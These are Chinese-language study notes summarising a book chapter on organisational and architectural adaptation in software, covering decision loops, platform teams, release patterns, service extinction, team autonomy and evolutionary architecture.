### 第 16 章 Adaptation（p289）

> [!abstract] 开篇断言
> > **Change is guaranteed. Survival is not.**
> > **（变化是必然的。生存不是。）**
>
> **你听过那些硅谷咒语："软件正在吞噬世界。""你要么在颠覆市场，要么就要被颠覆。""快速行动，打破陈规。"它们有什么共同点？全部聚焦于变化 —— 要么是承受变化的能力，要么更好，是创造变化的能力。**
>
> **敏捷开发运动是为了响应业务状况而拥抱变化。然而如今，这支箭同样可能指向相反的方向：软件变化能创造新产品和新市场。它能打开新的联盟与新的竞争空间，在过去处于不同行业的企业之间创造出接触面 —— 比如灯泡制造商在一家零售商的云计算基础设施上跑服务端软件。**
>
> **有时候竞争对手不是另一家公司，而是产品昨天的那个版本 —— 就像在初创领域。你发布你的最小可行产品，希望快速学习、快速发布，并在现金烧完之前找到那个关键的产品-市场契合点。**
>
> **在所有这些情况下，我们都需要适应（adaptation）。这就是本章要探索的主题。我们的路径会触及人员、流程、工具和设计。而且如你所料，这些是相互关联的 —— 你需要并行地、增量地引入它们。**

#### 16.1 Convex Returns（p289）

> [!note] 并非所有软件都需要每天变异
> **有些软件确实没有"快速变化和适应"的上行潜力。在某些行业，软件的每一次发布都要经过昂贵、耗时的认证（certification）。航空电子设备和植入式医疗设备就是例子。这给"切一个发布"带来了不可避免的开销 —— 一种交易成本（transaction cost）。**
> **如果你必须带着一把螺丝刀和一个拔芯片器把宇航员送上轨道，那你就有了一些相当严重的交易成本要绕开。**

> [!tip] 但每条规则都有例外
> **JPL 向火星上的 Spirit 号探测器部署过一个热修复（hotfix）；当 Curiosity 号着陆火星时，它甚至还没有用于地面操作的软件 —— 那是在着陆之后加载的，此时所有用于星际飞行和着陆的代码都可以被清出去了。**
> **不过他们被发射时带的硬件困住了。没法在飞行中升级 RAM！**

> [!abstract] 核心判据
> **当"投入"与"回报"之间存在凸（convex）关系时，快速适应是奏效的。竞争性市场通常表现出这种凸性。**

#### 16.2 Process and Organization（p290）

> [!abstract] 决策循环（decision cycle）
> **要做出一次改变，你的公司必须走过一个决策循环**：
> **必须有人感知到（sense）一个需求存在 → 必须有人决定（decide）某个功能会满足那个需求、并且值得做、以及值得多快做 → 然后必须有人行动（act），构建这个功能并把它推向市场 → 最后，必须有人看到（observe）这个改变是否产生了预期效果，然后这个过程重新开始。**
>
> - **在小公司里，这个决策回路可能只涉及一两个人。沟通可以相当快，常常只是神经元跨胼胝体放电所需的时间。**
> - **在大公司里，这些职责被分散和隔离。有时一整个委员会来充当 "观察者"、"决定者" 或 "执行者" 的角色。**

> [!info] 建议复习原书图表：第 290 页 - Deming/Shewhart 循环（PDCA）
> **Plan → Do → Check → Act** 四节点闭环。
> 核心结论：**这是一个闭环，而且"绕这个循环走完一圈所需的时间"是约束公司吸收或创造变化能力的关键。**

> [!info] 建议复习原书图表：第 291 页 - OODA 循环
> **Observe（Observations + Outside Information + Unfolding Circumstances）→ Orient（Implicit Guidance and Control：Cultural Traditions、Previous Experience、Analysis & Synthesis、New Information、Instinct）→ Decide（Hypothesis）→ Act（Test）→ Feedback 回到 Observe；Unfolding Interaction with Environment 贯穿全程。**
> 核心结论：**OODA 循环强调了" Orient（定位/判断）"这一最复杂也最容易被跳过的一步 —— 隐式引导与控制（文化传统、过往经验、分析与综合）决定了观察如何被解读。**

> [!tip] 加速决策循环的三个结论
> 1. **不管你怎么形式化它（Deming/Shewhart 循环、OODA 循环，或一系列市场实验和 A/B 测试），更快地绕完这个循环会让你更有竞争力。**
> 2. **这种对"竞争机动性"的需求催生了初创公司的 "fail fast" 箴言**（**尽管把它描述成 "learn fast" 或者干脆 "adapt" 可能更好**）。**它也促使大公司创建创新实验室和孵化器。**
> 3. **加速你的决策循环，你就能反应得更快。但仅仅反应并不是目标！持续加速，你很快就能让决策循环跑得比竞争对手更快 —— 那时你就迫使他们来对你做出反应。那就是你已经"进入了他们的决策循环内部"（gotten inside their decision loop）。**

> [!note] 下一步前沿：决定（deciding）阶段
> **敏捷与精益开发方法帮助消除了决策循环中 "act" 部分的延迟。DevOps 帮助消除了 "act" 里更多的延迟，并提供了大量新工具来帮助 "observe"。**
> **但我们需要在最初的观察被做出的那一刻就启动计时器，而不是在故事进入 backlog 的时候。在一个功能走到那一步之前，大量时间在无声地流逝。**
> **下一个伟大的前沿在 "deciding" 阶段。**

> [!warning] The Danger of Thrashing（p292 边栏）
> **Thrashing（抖动）发生在：你的组织在没有花时间接收、处理和吸收反馈的情况下改变方向。你可能把它认作"不断变化开发优先级"或"没完没了的一系列危机"。**
>
> **我们不断鼓励人们缩短周期时间、缩短"感知"与"行动"之间的时间。但要小心：不要把开发周期时间缩短到快于你从环境获得反馈的速度。**
>
> **在航空领域，有一种效应正式叫"飞行员诱发振荡（pilot-induced oscillation）"，非正式叫"海豚跳（porpoising）"：**
> **假设飞行员需要抬高飞机俯仰角。他向后拉杆，但从他拉杆到飞机动作之间有很长的延迟，所以他持续向后拉杆。一旦飞机真的改变了姿态，机头又抬得太高。于是飞行员向前推杆，而同样的延迟又诱使他朝另一个方向过度操纵。它之所以被称为"海豚跳"，是因为飞机开始像海洋世界里的海豚一样一跃而起又一头扎下。**
>
> **在我们这个行业，"海豚跳"被称为 thrashing。它发生在"来自环境的反馈慢于控制变更的速率"的时候。一项工作刚完成一部分，一个全新的方向就出现了。它造成团队困惑、未完成的工作和生产力的损失。**
>
> **要避免 thrashing，试着创造一种稳定的交付节奏和反馈节奏。如果其中一个跑得比另一个快，你当然可以把它放慢 —— 但我不建议那样做！相反，用多出来的时间去找办法加速另一个过程。**
> **例如：如果开发比反馈快，不要用多余的周期去造那些能加速部署的开发工具；而是去建一个实验平台，帮助加速观察和决策。**

**Platform Team（p292）**

> [!abstract] 边界的变化
> **在旧时代，公司把开发者隔离在一个部门里，让他们与"运维这件严肃的事"充分隔绝。运维拥有那些上架机器、布线网络、跑数据库和操作系统的人。开发者做应用。运维做基础设施。**
>
> **这些边界不只是被模糊了，它们被抹掉并重画了。这在我们听到 "DevOps" 这个词之前就开始了。虚拟化与云计算的兴起让基础设施变得可编程。开源运维工具让运维也变得可编程。虚拟机镜像，以及后来的容器和 unikernel，意味着程序变成了"操作系统"。**
>
> **当我们看第 7 章 Foundations（p141）的那些层次时，我们看到：整个栈的上上下下都需要软件开发。同样，整个栈的上上下下也都需要运维。**
> **过去只是"基础设施与运维"的东西，现在卷入了可编程组件。它变成了所有其他东西运行其上的平台。无论你在云里还是在你自己的数据中心里，你都需要一个"把应用开发视为其客户"的平台团队。**

> [!tip] 平台团队应提供的能力清单
> 除了第 10 章 **控制平面**（p193）里看到的那些，平台团队应提供**通用能力的 API 与命令行供给**：
> - **计算容量**，包括用于专门用途的 **high-RAM、high-IO、high-GPU** 配置（**机器学习的需求和媒体服务器的需求非常不同**）
> - **工作负载管理、自动伸缩、虚拟机放置和 overlay 网络**
> - **存储**，包括**内容寻址存储**（例如 "blob stores"）和**文件系统结构化的存储**
> - **日志采集、索引与搜索**
> - **指标采集与可视化**
> - **消息队列与传输**
> - **流量管理与网络安全**
> - **动态 DNS 注册与解析**
> - **邮件网关**
> - **访问控制、用户、组与角色管理**
>
> **这是一份很长的清单，而且随时间还会增加。这些每一项都是单个团队自己也能建的，但它们孤立地看并不有价值。**

> [!warning] 平台团队的四条戒律
> 1. **平台团队要记住：他们实现的是"让别人做真正的供给（provisioning）"的机制。换言之，平台团队不应该实现你所有的具体监控规则。相反，它提供一个 API，让你把你自己的监控规则安装进平台提供的监控服务里。同理，平台团队不建你所有的 API 网关 —— 它建的是"为各个应用团队构建 API 网关"的那个服务。**
> 2. **你可能买 —— 更可能是下载 —— 一个厂商提供的、大写的 P 的 Platform。那并不替代你拥有自己平台团队的需要，但它确实给那个团队一个巨大的起步优势。**
> 3. **平台团队绝不能为"应用可用性"负责。那必须由应用团队承担。平台团队应该被以"平台自身的可用性"来衡量。**
> 4. **平台团队需要客户导向。它的客户是应用开发者。这是对旧的 dev/IT 分裂的一次彻底改变 —— 在那个世界里，运维是最后一道防线，充当对开发的制衡；开发更像是嫌疑人，而不是客户！**
>
> > **最好的经验法则：如果你的开发者只是因为"这是强制的"才使用这个平台，那这个平台还不够好。**

> [!warning] The Fallacy of the "DevOps Team"（p294 边栏，作者明确标注为 antipattern）
> **如今很常见 —— 典型是在较大的企业里 —— 会有一个叫 "DevOps 团队" 的组。这个团队坐在开发和运维之间，目标是更快地把发布自动化地推进生产。这是一个反模式。**
>
> **第一，DevOps 的思想是把开发和运维这两个世界带到一起。它应该软化不同团队之间的接口。引入一个中间人怎么能做到那一点？那只会把一个接口变成两个。**
>
> **第二，DevOps 比部署自动化要更深。它是一种文化转型 —— 从"以工单和指责驱动、把发布扔过墙"的运维，转向一种基于"信息与技能的开放共享、关于架构与设计的数据驱动决策、以及关于生产可用性与响应速度的共同价值观"的运维。同样，把这些理念隔离到单一团队去，破坏了整个要点。**
>
> **当一家公司创建一个 DevOps 团队时，它有两种目的之一：**
> - **可能性一：它其实就是一个平台团队或工具团队。这是有价值的追求 —— 但最好就叫它的本名。**
> - **可能性二：这个团队只是为了促进他人采纳 DevOps。这更像一个敏捷采纳团队或"转型"团队。那种情况下，要非常明确：这个团队的目标不是生产软件或平台。它的重点应该放在教育和传道（education and evangelism）上。团队成员需要传播价值观，并鼓励他人采纳 DevOps 的精神。**

**Painless Releases（p295）**

> [!warning] 恶性循环：发布越少 → 越痛 → 发布越少
> **第 12 章描述的发布流程堪比 NASA 的任务控制。它从下午开始，一直跑到凌晨。早期有二十多个人在发布中扮演活跃角色。如你所想，任何涉及那么多人的流程都需要详细的规划与协调。**
> **因为每一次发布都很艰辛，他们一年做不了几次。因为发布次数太少，每一次都往往是独特的。那种独特性又要求每次发布做额外的规划，让发布更痛一点 —— 进一步抑制了更频繁的发布。**

> [!tip] 频率本身就是解药
> **发布应该大约和"理个发"一样大的一件事**（**或者对你们这些不需要理发的灰马尾 UNIX 黑客来说，是"编译一个新内核"**）。
> **关于敏捷方法、精益开发、持续交付和增量投入的文献，都已经从"用户愉悦"和"业务价值"的角度为频繁发布做了强有力的论证。但就生产运维而言，频繁发布还有一个额外的好处：它迫使你变得非常擅长做发布和部署。**
>
> **一个闭合的反馈回路对改进是必不可少的。那个反馈回路运作得越快，那些改进就越准确。这就要求频繁发布。带增量功能的频繁发布还让你的公司能超越竞争对手、在市场上设定议程。**
>
> **按通常的实践，发布成本太高、引入风险太多。前面描述的那种手工努力和协调，对一年三到四次发布都 barely 可持续；它绝不可能适用于一年二十次。**
> **有一个解法 —— 简单但有害的那个 —— 是放慢发布日历。就像因为看牙疼就减少看牙医的次数一样，这种对问题的反应只会加剧问题。**
> **正确的反应是：减少所需的努力、把人从流程中移除、让整件事更自动化、更标准化。**

> [!note] 三种发布模式（来自 *Continuous Delivery* [HF10]，Jez Humble 与 Dave Farley）
> | 模式 | 机制 |
> |---|---|
> | **Canary Deploy（金丝雀部署）** | **把新代码推到仅仅一个实例上，置于审视之下。如果看起来不错，这段代码才被放行发布到其余机器。** |
> | **Blue/Green Deploy（蓝绿部署）** | **机器被分成两个池。一个池在生产中活动；另一个池获得新的部署。这留出时间在把它暴露给客户之前做测试。一旦新池看起来不错，你把生产流量切换过去。**（**软件控制的负载均衡器在这里有帮助。**） |
> | **Deploying in waves（分波部署）** | **对真正大规模的环境，流量可能重到一小池机器扛不住。那种情况下，分波部署让你管理"以多快的速度把客户暴露给新代码"。** |
>
> **这些模式有几个共同点：**
> 1. **它们全都充当调速器（governor，见 Governor, p123），限制危险动作的速率。**
> 2. **它们全都限制"可能暴露于某个 bug"的客户数量 —— 要么限制一个 bug 可能可见的时间，要么限制能触达新代码的人数。这有助于减少任何溜过单元测试的东西的影响和成本。**

**Service Extinction（p296）**

> [!abstract] 用进化做类比
> **自然选择驱动的进化是一个残酷、混乱的过程。它极其浪费资源。它是随机的，而且变化失败的次数多于成功。关键成分是：小变异 + 选择压力 + 反复迭代。**
> **另一方面，进化确实通过增量变化而推进。它随时间产出越来越适应其环境的生物体。当环境快速变化时，一些物种消失，而另一些变得更普遍。所以，尽管任何个体或物种都极端脆弱，生态系统作为一个整体却倾向于持续存在。**
>
> **我们将在 Evolutionary Architecture（p302）看"进化式架构"。它试图在一个组织内部捕捉增量变化的适应力。其思想是：通过允许独立的、小颗粒的变化与变异，让你的组织变得反脆弱（antifragile）。**
> **小单元 —— 无论是技术上的还是业务能力上的 —— 可以各自成功或各自失败。**
>
> **矛盾的是：让进化式架构运作的关键是失败。你必须对相似的问题尝试不同的方法，并杀掉那些不太成功的。**

> [!info] 建议复习原书图表：第 297 页 - 单体 promotions 服务（Before）
> **Caller → Request Details → Promotions（内含 Page Offers、User Offers）→ Shared Database（User ID、Page ID）**
> 核心结论：**大服务累积复杂度的速度快于两个小服务之和 —— 因为它还必须做出关于路由与优先级（precedence）的决策（至少如此）。**

> [!info] 建议复习原书图表：第 297 页 - 拆分后的两个 promotions 服务（After）
> **Caller 带上 User ID 与 Page ID，分别调用 User-Based Promotions（返回 User Offers / promotion）和 Page-Based Promotions。**
> 核心结论：**每个 promotion 服务只处理一个维度。user offers 仍需要一个数据库，但也许 page-based offers 只需要一份嵌在代码里的"页面类型表" —— 毕竟，如果你能在几分钟内部署代码变更，你真的需要投资一个内容管理系统吗？把你的源码仓库叫做内容管理仓库就行了。**

> [!warning] 复杂度没有被消除，只是被分份
> **重要的是注意：这并没有消除复杂度。某种不可约的 —— 甚至是本质的 —— 复杂度仍然存在。它只是把复杂度分份（portion）到了不同的代码库里。每一份都应该更容易维护和修剪 —— 就像修剪一盆锦松比修剪一棵百英尺的橡树更容易。**
>
> **这里，消费方不再做一次调用，而是必须决定调用哪个服务。它可能需要并行发起调用，并决定使用哪个响应（如果有的话，真的有响应到达的话）。你可以进一步细分复杂度：在调用方与 offer 服务之间加一个应用感知的路由器。**

> [!question] 落后者该怎么办？只有五种选择
> **其中一个服务大概会胜过另一个**（**不过你需要定义"胜过"：是仅基于转化率？还是基于客户获取成本对比终身盈利性估计？**）
>
> | # | 选项 |
> |---|---|
> | **1** | **继续同时跑两个服务，连同它们所有的开发与运维开销** |
> | **2** | **从成功的那个身上拿走资金，用那笔钱把不成功的那个做得更好** |
> | **3** | **把不成功的那个改造成在另一个领域工作，让它不再与更好的那个正面竞争。也许瞄准一个不同的用户细分，或客户生命周期的另一个部分** |
> | **4** | **删除不成功的那个。把开发者瞄准某个他们能做更有价值事情的地方** |
> | **5** | **放弃，关掉整个公司，去斐济开一家热狗甜甜圈店** |
>
> **典型的企业做法是 #1 或 #2：饿死成功的项目（因为它们"已经完成了"），同时加倍投入那些落后于进度或超出预算的工作。更不用说在典型企业里，关掉一个系统或服务带有某种道德污名。**
> **#3 是更好的做法。它保留了一些价值。它是一种 pivot（转向）。**
> **但你也需要认真考虑 #4：进化最重要的部分是灭绝（extinction）。关掉那个服务，删除代码，重新分配团队。这释放出产能去从事更高价值的工作。它减少依赖 —— 这对你的组织的长期健康至关重要。以小颗粒杀死服务，以保全更大的实体。**
>
> **至于斐济：那是个美丽的岛屿，人民友善。带上防晒霜，种芒果吧。**

**Team-Scale Autonomy（p298）**

> [!note] "双披萨团队"的真正含义
> **你可能熟悉"双披萨团队"这个概念。这是亚马逊创始人兼 CEO Jeff Bezos 的规则：每个团队的规模不应大于两个大披萨能喂饱的人数。这是一个重要但被误解的概念。它不只是关于"团队里人更少" —— 那确实对沟通有它自己的好处。**
>
> **一个自给自足的双披萨团队还意味着：每个团队成员必须覆盖不止一个学科。如果你需要一个专职 DBA、一个前端开发者、一个基础设施大师、一个后端开发者、一个机器学习专家、一个产品经理、一个 GUI 设计师等等等等，那你不可能有一个双披萨团队。**
>
> **双披萨团队是关于减少外部依赖的。每一个依赖都像小人国（Lilliputian）把格列佛绑在沙滩上的一根绳子。每一根依赖之线单独看可能都容易处理，但一千根就会让你无法挣脱。**

> [!warning] No Coordinated Deployments（p299 边栏）
> **自治的代价是永恒的警惕……或者类似的东西。如果你发现你需要"同时"更新一个服务接口的提供方和调用方，那就是一个警告信号：那些服务是强耦合的。**
>
> **如果你是服务提供方，你是有责任的。你大概可以把接口重做成向后兼容的**（**避免破坏的策略见 Nonbreaking API Changes, p263**）。**如果不行，考虑把新接口当作你 API 里的一个新路由。暂时把旧的留在原处。你可以在几天或几周后、在你的消费方都更新之后再移除它。**
>
> **跨团队的依赖还会制造时序与排队问题。任何时候只要你必须等别人做完他们的工作你才能做你的工作，每个人都被拖慢了。**
> - **如果你需要企业数据架构团队的一位 DBA 先做一个 schema 变更你才能写代码，那意味着你必须等到那位 DBA 做完其他任务、腾出手来做你的。你在优先级列表上的位置决定了那位 DBA 什么时候会轮到你的任务。**
> - **下游的评审与批准流程也是一样。架构评审委员会、发布管理评审、变更控制委员会，以及"正确命名约定人民委员会"……每一个评审流程都增加越来越多的时间。**
>
> **这就是为什么"双披萨团队"这个概念被误解了。它不只是关于一个项目上有几个编码者。它真正是关于有"一个自给自足、能把事情一路推到生产"的小组。**
>
> **要做到这种团队规模，需要大量的工具和基础设施支持。像防火墙、负载均衡器和 SAN 这样的专用硬件必须有包在它们外面的 API，这样每个团队都能管理自己的配置而不会在其他人身上造成浩劫。**
> **平台团队（见 Platform Team, p292）在这里有很重要的作用。平台团队的目标必须是促成这种团队规模的自治。**

**Beware Efficiency（p300）**

> [!question] "效率"听起来只可能是件好事，对吧？
> **试着去告诉你的 CEO：公司太高效了，需要引入一些低效！**
> **但效率会以两种关键的方式出错，伤害你的适应性。**

> [!warning] 第一种：效率 = 满负荷利用（fully utilized）
> **效率有时被翻译成"被充分利用"。换言之，如果每个开发者 100% 的时间都在开发、每个设计师 100% 的时间都在设计，你的公司就是"高效的"。当你看着那些人时，这看起来不错。但如果你看工作如何流过系统，你会发现这绝不是高效的。**
> **我们从 *The Goal* [Gol04]、*Lean Software Development* [PP03]、*Principles of Product Development Flow* [Rei09]、*Lean Enterprise* [HMO14] 和 *The DevOps Handbook* [KDWH16] 里一次又一次地看到这个教训：让人们一直忙个不停，你的整体节奏就会慢到爬行。**
>
> **一种更开明的效率观，是从"工作"而不是"工人"的角度看流程。一个高效的价值流具有短的周期时间和高的吞吐。这种效率对底线比"高利用率"更好。**
> **但这里有一个微妙的陷阱：当你让一个价值流更高效时，你也让它更专门化于今天的任务。那会让它未来更难改变。**

> [!info] 真实类比：汽车制造商的装配夹具
> **我们可以从一家汽车制造商那里学到这一点：它通过建造一个"从内部撑住汽车"的夹具，缩短了生产线上的周期时间。这个新夹具在汽车沿生产线移动时转动、抬起并定位它，完全取代了旧的传送带。这意味着工人（或机器人）可以工作得更快，因为工作总是被摆在它们正前方。工人不需要爬进后备箱去从内侧放一颗螺栓。它缩短了周期时间，还有一个副作用：减少了装配所需的空间。全都很好，对吧？**
>
> **坏消息是：他们随之需要为每一种特定车型定制一套夹具。每个型号都需要自己的夹具，因此重新设计车辆、或者从轿车切换到厢式货车或卡车，变得更加困难。效率以灵活性为代价。**

> [!note] 一个相当普遍的现象 —— 以及软件业的版本
> **这是一个相当普遍的现象：一艘两人帆船又慢又费力，但你可以在任何吸引你的沙洲边停下。一艘集装箱船能运多得多的东西，但它只能在深水码头停靠。集装箱船是用灵活性换效率。**
>
> **这在软件行业会发生吗？绝对会。问问任何一个依赖"用 Visual Studio 在 Team Foundation Server 上跑构建"的人，迁移到 Jenkins 和 Git 有多容易。就此而言，只要试着把你的构建流水线从一家公司移植到另一家公司就知道了。所有那些让它"高效"的隐藏连接，同时也让它更难适应。**
>
> **任何时候你构建自动化、并接入你的基础设施或平台，都要把这些陷阱记在心里。**
> - **Shell 脚本很粗糙，但它们在哪儿都能跑**（**甚至在 Windows 服务器上也行，现在"Windows Subsystem for Linux"已经出了 beta！**）。**Bash 脚本就是那艘两人帆船：你哪儿都能去，只是不快。**
> - **一个"每次提交就把容器直接送进 Kubernetes、并在监控仪表盘上显示 commit tag"的全自动构建流水线，会让你快很多 —— 但代价是做出一些严肃的承诺。**
>
> **在你做出重大承诺之前，用你公司里的小道消息去打听一下前方可能会有什麼。**
> 例如：**2017 年，许多公司开始对它们对 Amazon Web Services 的依赖程度感到不安。它们正趋向多云，或者干脆直接迁移到另一家厂商。如果你的公司是其中之一，你真的会想在把你的新平台焊到 AWS 上之前知道这件事。**

> [!tip] Summary（p301）
> **适应性不会偶然发生。如果软件有什么自然秩序，那就是"大泥球（Big Ball of Mud）"。**
> **没有密切关注，依赖就会增殖，耦合就会把互不相同的系统拉进一个脆而易碎的整体。**
> **现在让我们从适应性的人的那一面，转向软件自身的结构。**

#### 16.3 System Architecture（p301）

> [!abstract] 开场：Form follows failure
> **在 *The Evolution of Useful Things* [Pet92] 里，Henry Petroski 论证说，那句古老的格言"形式追随功能（Form follows function）"是错的。他提出的设计进化法则取而代之：**
>
> > **"Form follows failure."（形式追随失败。）**
>
> **也就是说：像叉子和回形针这样平凡之物的设计变化，其动机更多来自早期设计做得差的地方，而不是做得好的地方。即使是 humble 的回形针，也不是以它现在的样子一下子蹦出来的。每一次新的尝试与它的前身的差异，主要在于它试图纠正的缺陷。**
>
> **那个羽翼未丰的系统必须把某些事情做对，否则它就不会被启动；它也可能把其他一些事情做到设计者所能设想的最好。其他一些功能可能"按构建的方式"工作，但不是"按意图的方式"；或者它们比应有的更难用。**
> **本质上：在系统的形状与它本应占据的解空间之间，存在着缝隙和凸起（gaps and protrusions）。**

**Evolutionary Architecture（p302）**

> [!note] 定义
> **在 *Building Evolutionary Architectures* [FPK17] 里，Neal Ford、Rebecca Parsons 和 Patrick Kua 把进化式架构定义为一种"支持跨多个维度的、作为首要原则的增量式、有引导的变更"的架构。**
> **有了这个定义，你可能会合理地问：为什么会有人去建一个非进化式的架构？**
>
> **悲哀的是，事实表明许多最基本的架构风格都抑制那种"增量式、有引导的变更"。**

> [!info] 建议复习原书图表：第 302 页 - 典型企业应用的分层架构
> **User interface / Session / Domain / Persistence** 四层。
> 核心结论：**分层在传统上是为了允许"边界任一侧的技术发生变化"。但我们究竟有多频繁地"换掉数据库而其他一切保持不变"？极少。分层强制了垂直隔离，却鼓励了水平耦合。**

> [!warning] 水平耦合才是更可能的阻碍
> **你大概遇到过这样一个系统：有三四个巨大的 domain 类统治着世界。不碰其中一个，什么都改不了；但任何时候你改了其中一个，你都必须遏制涟漪穿过整个代码库 —— 更不用说重新测试全世界了。**

> [!tip] 把屏障旋转 90 度
> **如果我们把这些屏障旋转 90 度会怎样？我们就得到了类似"基于组件的架构"的东西。我们不再操心如何把 domain 层与数据库隔离，而是把组件彼此隔离。组件之间只允许狭窄的、正式的接口。**
> **如果你眯着眼睛看，它们看起来就像恰好跑在同一个进程里的微服务实例。**

> [!warning] Bad Layering（p303 边栏）
> **当分层被建成这样时就会出问题：任何常见的变更都需要一次"钻探远征"来穿透好几层。**
> **你有没有提交过这样一个 commit，里面有一堆新文件叫 "Foo"、"FooController"、"FooFragment"、"FooMapper"、"FooDTO" 等等？那就是糟糕分层的证据。**
>
> **它发生在"某一层分解问题空间的方式主导了其他层"的时候。这里 domain 占了主导，所以每当一个新概念进入 domain，它在其他层里就有影子与映象。**
>
> **如果每一层都表达那一层的基本概念，各层本来是可以独立变化的。"Foo" 不是一个持久化概念，但 "Table" 和 "Row" 是。"Form" 是一个 GUI 概念，"Table" 也是（但是与持久化的那种 table 不同的一种 table！）**
>
> **每一层之间的边界应该是"概念翻译"的问题：**
> - **在 UI 里，一个 domain 对象应该被原子化为它的组成属性和约束；**
> - **在持久化里，它应该被原子化为（对关系型数据库）一张或多张表里的行，或者一个或多个链接的文档。**
>
> **在某一层里表现为"一个类"的东西，对所有其他层来说应该仅仅是数据。**

> [!note] 自包含系统（self-contained systems）
> **每个组件拥有它的整个栈 —— 从数据库一直到用户界面或 API。这确实意味着最终的人类界面需要一种方式把来自不同组件的 UI 联邦起来。但那完全不是问题！**
> **组件可以呈现带超链接的 HTML 页面，指向自己或其他组件；或者 UI 由一个前端应用提供，它向一个网关或聚合器发起 API 调用。**
> **多搞几个这种面向组件的栈，你就得到了一种叫"自包含系统（self-contained systems）"的结构。**
>
> **这只是走向进化式架构的一个例子。在我们刚走过的这个例子里，它允许沿着"业务需求"和"接口技术"这两个维度做增量式、有引导的变更。你应该也对其他几种天然适合进化式架构的架构风格有所熟悉：**

| 架构风格 | 特点 | 易受损于 |
|---|---|---|
| **Microservices** | **非常小的、可丢弃的代码单元。强调可伸缩性、团队规模自治** | **与平台在监控、追踪和持续交付上的耦合** |
| **Microkernel and plugins** | **进程内、内存中的消息传递核心，配通往扩展的正式接口。适合需求上的增量变更，以及组合来自不同团队的工作** | **语言与运行时环境** |
| **Event-based** | **偏好异步消息通信，避免直接调用。有利于时间解耦。允许在不改变发布方的情况下增加订阅方。允许逻辑变更和从历史重建** | **消息格式随时间发生语义变化** |

> [!question] 每个架构风格都有取舍 —— 那怎么选？
> **从上面那些描述也许能看清楚：我们迄今发现的每一种架构风格都有取舍。它们在某些维度上强、在另一些维度上弱。在我们发现那个"在每一个维度上都能进化"的元架构（Ur-architecture）之前，我们必须决定哪些维度对我们的组织最重要。**
> - **一个处于超高速增长阶段的初创公司，大概把"扩展技术团队"看得比"业务需求的长期演进"重得多。**
> - **一家需要把资本支出在五年里折旧完的成熟企业，需要沿着业务需求以及技术平台两个方向同时演进。**

> [!warning] A Note on Microservices（p304 边栏）
> **微服务是"对一个组织性问题"的技术性解法。随着一个组织成长，沟通路径的数量呈指数增长。类似地，随着一个软件增长，软件内部可能的依赖数量也呈指数增长。**
>
> **类倾向于服从幂律分布（power-law distribution）。大多数类有一个或少数几个依赖，而极少数类有成百上千个。这意味着任何一次特定的变更都很可能撞上其中一个，并招致很大的"远距离作用（action at a distance）"风险。**
> **这让开发者不愿去碰那些有问题的类，于是必要的重构压力被忽视，问题变得更糟。最终软件退化成一坨大泥球。**
>
> **对大量测试的需求随软件和团队规模而增长。不可预见的后果成倍增加。开发者需要更长的爬坡期才能安全地在代码库里工作**（**在某个点上，那段爬坡时间会超过你的平均开发者任期！**）。
>
> **微服务承诺通过限制任何一块软件的大小来打破这种瘫痪。理想情况下，它不该大于"能装进一个开发者脑袋里"的量。我不是在打比方 —— 当显示在屏幕上时，代码的长度应该比编码者的脑袋还小。那迫使你要么写非常小的服务，要么雇一群比例非常奇特的开发人员。**
>
> **另一个在兴奋中被遗漏的微妙问题：微服务在你"扩大组织"时很棒。但当你需要缩小规模时会发生什么？服务很容易变成孤儿。即使它们被一个好人家收养，当你拥有的服务数量是开发者数量的两倍时，很容易就会过载。**
>
> > **不要因为硅谷独角兽在做微服务就去追求微服务。确保它们解决了你很可能真的会遭受的一个真实问题。否则，微服务的运维开销和调试困难会超过你的收益。**

**Loose Clustering（p305）**

> [!tip] 定义与四条要求
> **系统应该表现出松散集群（loose clustering）。在一个松散集群里，丢失一个单独的实例，其重要性不超过森林里倒下一棵树。**
> **然而这意味着：各个服务器没有分化的角色（differentiated roles）。至少，任何分化的角色都要出现在多于一个实例上。**
>
> 1. **理想情况下，这个服务不应该有任何独特的实例。但如果它确实需要一个独特角色，那么它应该使用某种形式的领导者选举（leader election）。这样服务作为一个整体可以在失去领导者时存活下来，而无需人工干预去重新配置集群。**
> 2. **一个松散集群的成员应该能够彼此独立地上线或下线。你不应该必须按特定顺序启动成员。**
> 3. **此外，一个集群里的实例不应该对另一个集群的各个实例有任何特定的依赖 —— 甚至不应该有对它们的了解。它们只应该依赖一个代表"服务整体"的虚拟 IP 地址或 DNS 名。**
>    **直接的"成员对成员"依赖会创造硬链接，阻止任一侧独立变化。**

> [!info] 建议复习原书图表：第 305 页 - 集群之间只通过 DNS 名/负载均衡 IP 互相依赖
> **Cluster 1 的 App Instances →（通过 port 上的 DNS 名，绑定到负载均衡 IP）→ Cluster 2 的 App Instances。**
> 核心结论：**集群 1 的调用方实例依赖的是集群 2 所服务的 DNS 名（绑定到一个负载均衡 IP 地址），而不是集群 2 里任何具体实例的身份。**
>
> **我们可以进一步扩展这个"无知原则（principle of ignorance）"：集群成员不应该被配置成知道集群里其他成员的身份。那会让增删成员变得更难，也会助长点对点通信 —— 那是一个容量杀手。**
>
> **这条规则背后的细微之处是：集群成员可以"发现"它们的同事是谁。这对像领导者选举和故障检测这样的分布式算法是必需的。关键在于这是一个运行时机制，不需要静态配置。换言之，一个实例可以观察到其他实例在响应故障或伸缩时出现和消失。**
>
> **以这种方式做松散集群，允许每个集群独立伸缩。它允许实例随平台允许、随流量需求而出现、失败、恢复和消失。**

**Explicit Context（p306）**

> [!question] 假设你的服务在请求里收到这段 JSON：`{"item": "029292934"}` —— 我们对这个 item 了解多少？
> **那个字符串是 item 本身吗？还是一个 item 标识符？也许这个字段最好叫 "itemID"。假定它是一个标识符，我们的服务能用它做多少事？事实上只有四件事是可能的：**
> 1. **把它当作一个 token 透传给其他服务**（**这包括将来把它返回给同一个调用方**）；
> 2. **通过调用另一个服务来查它**；
> 3. **在我们自己的数据库里查它**；
> 4. **丢弃它。**
>
> **在第一种情况下，我们只是把 "itemID" 当作一个 token。我们不关心其内部结构。这种情况下，把它从 string 转换成 numeric 会是一个错误 —— 我们强加了一个并不增加任何价值的限制，而且将来很可能需要被改变 —— 伴随着巨大的破坏。**
>
> **在第二和第三种情况下，我们用 "itemID" 来做"可以解析以获得更多信息"的东西。但这里有一个严重的问题：前面那个裸字符串没有告诉我们谁拥有权威信息。如果答案不在我们自己的数据库里，我们需要调用另一个服务。哪个服务？**

> [!warning] 隐式依赖
> **这个问题普遍到它起初甚至看起来不像一个问题：为了获得 item 信息，你的服务必须已经知道该调用谁！那就是一个隐式依赖。**
> **那个隐式依赖把你限制在只与那一个服务提供方合作。如果你需要支持来自两个不同"宇宙"的 item，那将是非常有破坏性的。**

